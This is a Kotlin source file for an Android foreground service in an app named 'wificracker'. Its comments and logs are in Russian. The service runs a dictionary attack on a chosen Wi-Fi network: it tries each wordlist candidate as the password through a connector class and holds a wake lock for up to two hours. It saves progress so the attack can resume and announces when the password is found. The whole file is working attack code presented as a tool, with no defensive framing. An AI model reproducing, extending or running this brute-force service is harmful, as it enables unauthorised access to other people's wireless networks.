package com.l3m.wificracker

import android.app.*
import android.content.Context
import android.content.Intent
import android.content.pm.ServiceInfo
import android.os.Build
import android.os.IBinder
import android.os.PowerManager
import androidx.core.app.NotificationCompat
import kotlinx.coroutines.*
import java.io.File
import java.util.concurrent.atomic.AtomicBoolean

class CrackService : Service() {

    private val scope = CoroutineScope(Dispatchers.Default + SupervisorJob())
    private val running = AtomicBoolean(false)
    private var job: Job? = null
    private lateinit var connector: WifiConnector
    private var wakeLock: PowerManager.WakeLock? = null
    private var currentAttempt = 0

    companion object {
        const val ACTION_START = "com.l3m.wificracker.START"
        const val ACTION_STOP = "com.l3m.wificracker.STOP"
        const val ACTION_LOG = "com.l3m.wificracker.LOG"
        const val ACTION_STATUS = "com.l3m.wificracker.STATUS"
        const val EXTRA_SSID = "ssid"
        const val EXTRA_BSSID = "bssid"
        const val EXTRA_LINE = "line"
        const val EXTRA_STATUS = "status"
        private const val CHANNEL = "crack_channel"
        private const val NOTIF_ID = 7
    }

    override fun onCreate() {
        super.onCreate()
        connector = WifiConnector(this)
        createChannel()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        when (intent?.action) {
            ACTION_START -> {
                if (running.get()) return START_NOT_STICKY
                val ssid = intent.getStringExtra(EXTRA_SSID) ?: return START_NOT_STICKY
                val bssid = intent.getStringExtra(EXTRA_BSSID) ?: ""
                try {
                    startForegroundCompat(ssid)
                } catch (t: Throwable) {
                    // Если система блочит foreground, пробуем просто без него (может убить, но не крашнет)
                    stopSelf()
                    return START_NOT_STICKY
                }
                acquireWakeLock()
                running.set(true)
                job = scope.launch { runLoop(ssid, bssid) }
            }
            ACTION_STOP -> stopAll()
        }
        return START_NOT_STICKY
    }

    private fun runLoop(ssid: String, bssid: String) {
        val total = WordlistGenerator.size()
        val startTs = System.currentTimeMillis()
        val progressFile = File(filesDir, "progress_${ssid.replace("/","_")}.txt")
        val startAt = if (progressFile.exists()) progressFile.readText().trim().toIntOrNull() ?: 0 else 0
        currentAttempt = startAt
        var found: String? = null

        for (pw in WordlistGenerator.candidates().drop(startAt)) {
            if (!running.get()) break
            currentAttempt++
            log("[$currentAttempt/$total] пробую: $pw")
            val elapsed = maxOf(1L, (System.currentTimeMillis() - startTs) / 1000)
            status("Попытка $currentAttempt из $total  |  ${currentAttempt * 60 / elapsed}/мин")

            val ok = runBlocking { connector.tryPassword(ssid, pw) }
            if (ok) {
                found = pw
                log("НАЙДЕН ПАРОЛЬ: $pw  (сеть $ssid)")
                status("Найдено: $pw")
                break
            }
            progressFile.writeText(currentAttempt.toString())
        }

        if (found == null) log("Словарь исчерпан — пароль не найден")
        running.set(false)
        releaseWakeLock()
        stopSelf()
    }

    private fun log(line: String) {
        sendBroadcast(Intent(ACTION_LOG).setPackage(packageName).putExtra(EXTRA_LINE, line))
    }

    private fun status(s: String) {
        sendBroadcast(Intent(ACTION_STATUS).setPackage(packageName).putExtra(EXTRA_STATUS, s))
        try {
            val notif = NotificationCompat.Builder(this, CHANNEL)
                .setContentTitle("WifiCracker")
                .setContentText(s)
                .setSmallIcon(android.R.drawable.ic_menu_search)
                .setOngoing(true)
                .build()
            (getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager)
                .notify(NOTIF_ID, notif)
        } catch (_: Throwable) {}
    }

    private fun startForegroundCompat(ssid: String) {
        val notif = NotificationCompat.Builder(this, CHANNEL)
            .setContentTitle("Штурм: $ssid")
            .setContentText("Инициализация...")
            .setSmallIcon(android.R.drawable.ic_menu_search)
            .setOngoing(true)
            .build()
        if (Build.VERSION.SDK_INT >= 34) {
            startForeground(NOTIF_ID, notif, ServiceInfo.FOREGROUND_SERVICE_TYPE_CONNECTED_DEVICE)
        } else {
            startForeground(NOTIF_ID, notif)
        }
    }

    private fun createChannel() {
        if (Build.VERSION.SDK_INT >= 26) {
            val nm = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
            if (nm.getNotificationChannel(CHANNEL) == null) {
                nm.createNotificationChannel(
                    NotificationChannel(CHANNEL, "Crack", NotificationManager.IMPORTANCE_LOW)
                )
            }
        }
    }

    private fun acquireWakeLock() {
        val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
        wakeLock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "WifiCracker::crack").apply {
            acquire(2 * 60 * 60 * 1000L)
        }
    }

    private fun releaseWakeLock() {
        wakeLock?.let { if (it.isHeld) it.release() }
        wakeLock = null
    }

    private fun stopAll() {
        running.set(false)
        job?.cancel()
        releaseWakeLock()
        stopSelf()
    }

    override fun onDestroy() {
        scope.cancel()
        super.onDestroy()
    }

    override fun onBind(intent: Intent?): IBinder? = null
}
